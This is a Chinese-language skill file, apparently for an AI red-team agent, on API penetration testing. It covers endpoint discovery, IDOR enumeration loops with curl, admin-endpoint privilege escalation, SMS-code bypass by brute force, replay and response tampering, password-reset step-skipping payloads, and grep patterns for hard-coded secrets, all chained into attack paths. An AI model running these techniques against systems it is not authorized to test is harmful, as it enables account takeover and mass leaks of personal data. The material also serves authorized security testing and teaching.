# api-tester · API 安全测试专项 Skill

> 面向现代微服务架构的高级API接口安全测试器。
> 覆盖越权、业务逻辑绕过、参数逻辑跳过、凭据链组合测试。

---

## 一、API 侦察前置

### 1.1 端点发现

```bash
# 从JS文件提取API端点
python3 LinkFinder.py -i target.js -o cli
python3 SecretFinder.py -i target.js -o cli

# 从流量抓包提取端点
# Burp Suite → Target → Site Map → 右键 → Engagement Tools → Discover Content

# 从Swagger/OpenAPI文档提取
curl -s http://target.com/v2/api-docs | jq '.paths' > endpoints.json
curl -s http://target.com/swagger-ui.html | grep "url:"

# 常见API路径规律
/api/v1/...
/api/v2/...
/api/v3/...
/api/v4/...          # ← 注意版本递增规律
/rest/...
/graphql          # GraphQL端点
/graphiql         # GraphQL调试界面
```

### 1.2 认证机制识别

```
常见认证方式：
├── Bearer Token（JWT）
│   └── 检测：Authorization: Bearer eyJ...
├── API Key（Query/Header）
│   └── 检测：X-API-Key: xxx / ?api_key=xxx
├── Session Cookie
│   └── 检测：JSESSIONID / PHPSESSID / ASP.NET_SessionId
├── OAuth2.0
│   └── 检测：access_token 字段
├── Basic Auth
│   └── 检测：Authorization: Basic base64(...)
└── 自定义加密（前端加密）
    └── 检测：password字段为密文 / BRE:前缀响应
```

---

## 二、越权与业务逻辑脆弱性

### 2.1 水平越权（IDOR）检测

```bash
# 标准检测端点
GET /api/v4/users/{id}
GET /api/v4/orders/{order_id}
GET /api/v4/workers/{worker_id}
GET /api/v4/companies/{company_id}

# 测试手法（以 /api/v4/users/{id} 为例）
# Step1：注册并登录低权限账户（如 ID=288），提取 Authorization Token
TOKEN="eyJ..."

# Step2：保持Token不变，遍历其他用户ID
for id in $(seq 280 300); do
  curl -s -H "Authorization: Bearer $TOKEN" \
       http://target.com/api/v4/users/$id | jq
done

# Step3：判断是否存在越权
# 成功越权特征：
#   - 返回200 + 其他用户手机号/邮箱/姓名
#   - 返回敏感字段（身份证号/照片URL）
```

```bash
# 批量IDOR检测（配合Burp Intruder）
# Attack Type: Pitchfork
# Payload1（URL中的ID）：数值序列
# Payload2（响应字段）：grep-match 匹配敏感关键词
#   grep-match: 手机号 regex / 邮箱 regex / "idCard"
```

### 2.2 垂直越权检测

```bash
# 检测低权限用户能否访问高权限接口
# Step1：正常管理员账号访问 /api/v4/admin/users → 保存响应
# Step2：低权限账号访问同一端点 → 对比响应

# 常见垂直越权端点
POST /api/v4/admin/users/create
POST /api/v4/admin/roles/assign
GET  /api/v4/admin/logs
POST /api/v4/admin/config/update
DELETE /api/v4/admin/users/{id}
```

### 2.3 短信验证码逻辑绕过

```
漏洞成因：
后端未在服务端对验证码与当前会话（Session/Token）进行强绑定校验，
或者通过特定万能验证码（如 123456）即可通过验证。

测试手法：
1. 抓取验证码发送请求 → 观察响应中是否有验证码明文返回
2. 验证码提交阶段 → 尝试空验证码 / 万能验证码
3. 同一验证码多次使用（重放攻击）
4. 验证码爆破（4位纯数字 → 10分钟可爆破）
5. 修改响应包：将 {"status":"fail"} 改为 {"status":"success"}

关键端点：
POST /api/v4/accounts/sendCode
POST /api/v4/accounts/verifyCode
POST /api/v4/accounts/register
POST /api/v4/accounts/resetPassword
```

### 2.4 敏感数据集体越权泄露

```bash
# 员工全量数据泄露
GET /api/v4/workers
# 成功响应示例（严重漏洞）：
# [{"id":1,"name":"张三","phone":"138...","idCard":"320..."},...]

# 企业核心资产泄露
GET /api/v4/companies
# 成功响应示例：
# [{"uscc":"913..."","contactName":"..."","contactPhone":"..."},...]

# 组织架构泄露
GET /api/v4/users
GET /api/v4/roles
GET /api/v4/departments
GET /api/v4/permissions
```

---

## 三、参数逻辑跳过（Parameter Logic Skip）

### 3.1 核心生效机理

```
漏洞原理：
后端系统若未在最终接口校验前序步骤的成功状态标识（State），
仅依赖客户端传入的步骤控制参数，
攻击者即可通过伪造当前阶段变量实现无凭据越权。
```

### 3.2 参数命名规律深度速查表

| 参数分类 | 典型规律示例 | 绕过手法 |
|----------|--------------|----------|
| **数字递增型** | `type=step1` → `step2` → `step3` | 直接跳至最后一步 |
| **功能编号型** | `type=GetPwd1` → `GetPwd2` → `GetPwd3` | 修改为最后一步编号 |
| **操作类型型** | `action=send` → `verify` → `reset` | 跳过verify直接reset |
| **状态机模型** | `status=input` → `verify` → `complete` | 直接传complete |
| **命令控制型** | `cmd=phone` → `code` → `password` | 跳过中间步骤 |
| **模式/版本** | `mode=1`/`mode=2` | 直接mode=2 |
| **阶段控制** | `phase=1`/`phase=2`/`phase=3` | 直接phase=3 |
| **布尔开关** | `needVerify=1` → 改为 `needVerify=0` | 关闭验证 |

```bash
# 实战测试：密码重置跳过
# 正常流程：输入手机号 → 发送验证码 → 输入验证码 → 设置新密码
# 绕过尝试1：直接访问最后一步API
POST /api/v4/accounts/resetPassword
{"phone":"攻击目标手机号","newPassword":"NewPass123!"}

# 绕过尝试2：修改阶段参数
POST /api/v4/accounts/resetPassword
{"phone":"xxx","code":"随意","type":"GetPwd3"}

# 绕过尝试3：添加跳过参数
POST /api/v4/accounts/resetPassword
{"phone":"xxx","skipVerify":"true","bypass":"1"}
```

---

## 四、凭据接口发现与高价值链组合

### 4.1 从JS提取关键凭据

```bash
# 提取API Key / Secret / Token
grep -r "api.key\|secret\|token\|password\|encrypt" js_files/ 

# 提取硬编码凭证（高危！）
grep -rE "[\"\'][A-Za-z0-9+/]{20,}={0,2}[\"\']" js_files/

# 提取加密相关关键词
grep -r "CryptoJS\|DES\|AES\|RSA\|MD5\|Base64\|encrypt\|decrypt" js_files/
```

### 4.2 高价值链组合测试

```
攻击链示例：
1. JS中提取API Key → 2. 调用内部API → 3. 获取用户列表 → 4. IDOR越权 → 5. 获取管理员账号 → 6. 登录后台

具体步骤：
├── Step1：从JS找到内部API调用（如 /api/v4/internal/...）
├── Step2：尝试不带认证直接调用内部API
├── Step3：若需要认证，从JS提取硬编码API Key
├── Step4：调用成功 → 获取敏感数据
└── Step5：利用获取的数据进一步攻击（密码重置/越权）
```

---

## 五、API 测试检查清单

```
□ 是否已提取所有API端点（JS + Swagger + 流量）
□ 是否识别了认证机制（JWT/Session/API Key）
□ 是否测试了水平越权（IDOR）
□ 是否测试了垂直越权（低权限→高权限接口）
□ 是否测试了短信验证码绕过
□ 是否测试了参数逻辑跳过
□ 是否从JS提取了硬编码凭据
□ 是否测试了敏感数据批量泄露
□ 是否尝试了高价值链组合攻击
□ 测试结果是否已归档至 work-space/[目标]/findings/
```

---

## 六、速查表

| 漏洞类型 | 关键端点 | 测试工具 | 优先级 |
|----------|----------|----------|----------|
| 水平越权（IDOR） | `/api/v4/users/{id}` | Burp Intruder / curl | ⭐⭐⭐⭐⭐ |
| 垂直越权 | `/api/v4/admin/*` | 手工切换Token | ⭐⭐⭐⭐⭐ |
| 短信验证码绕过 | `/api/v4/accounts/*` | Burp Repeater | ⭐⭐⭐⭐ |
| 参数逻辑跳过 | 多步骤业务流 | 手工修改参数 | ⭐⭐⭐⭐ |
| 敏感数据泄露 | `/api/v4/workers` | curl / Burp | ⭐⭐⭐⭐⭐ |
| JWT攻击 | 任何返回JWT的接口 | jwt_tool / jwtcrack | ⭐⭐⭐⭐ |
| 批量ID遍历 | 任何带ID参数的接口 | ffuf / Burp Intruder | ⭐⭐⭐⭐ |
| GraphQL注入 | `/graphql` | InQL / GraphQLmap | ⭐⭐⭐ |

---

## 七、与其他 Skill 的协同

### 7.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **js-reverse-mcp** | JS逆向提取API端点，api-tester进行批量测试 | 先通过js-reverse-mcp从前端JS提取API端点，再通过api-tester进行越权测试 |
| **sqli-tester** | API参数注入测试 | 当API端点存在SQL注入时，调用sqli-tester进行深度利用 |
| **pentest-workflow** | api-tester作为Phase 2的核心模块 | 在测试阶段，优先执行API安全测试（越权/逻辑绕过） |
| **memory** | API漏洞录入knowledge base | 发现新的API越权手法，录入 `08_logic/` 或 `07_auth/` |
| **work-space** | 测试结果归档至 `findings/` | 所有API漏洞必须归档至 `work-space/[目标]/findings/vuln-list.json` |

### 7.2 典型工作流

```
[Phase 1: 侦察阶段]
    ↓
    js-reverse-mcp：从JS提取API端点
    ↓
[Phase 2: 测试阶段]
    ↓
    api-tester：越权测试（IDOR/垂直越权）
    ↓
    api-tester：参数逻辑跳过测试
    ↓
    sqli-tester：API参数注入测试（若发现SQL注入）
    ↓
[Phase 3: 报告阶段]
    ↓
    归档至 work-space/[目标]/findings/
    ↓
[Phase 4: 闭环阶段]
    ↓
    录入 memory/08_logic/ 或 memory/07_auth/
```

### 7.3 跨 Skill 调用示例

**场景：API越权测试 + JS逆向**

```bash
# Step1：通过 js-reverse-mcp 提取API端点
# （在Chrome DevTools Console执行）
fetch('/static/js/app.js').then(r => r.text()).then(t => {
    let endpoints = t.match(/\/api\/v\d+\/[\w\/]+/g);
    console.log(endpoints);
});

# Step2：将端点保存至 work-space/[目标]/recon/api-endpoints.txt

# Step3：通过 api-tester 进行越权测试
# （使用低权限Token访问高权限端点）
TOKEN="eyJ..."
for endpoint in $(cat api-endpoints.txt); do
    curl -s -H "Authorization: Bearer $TOKEN" \
         "http://target.com$endpoint" | jq
done

# Step4：发现越权漏洞，归档至 findings/
# （参考 work-space/01_实战工作空间管理细则.md）
```

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System  
**状态**：✅ 已完成
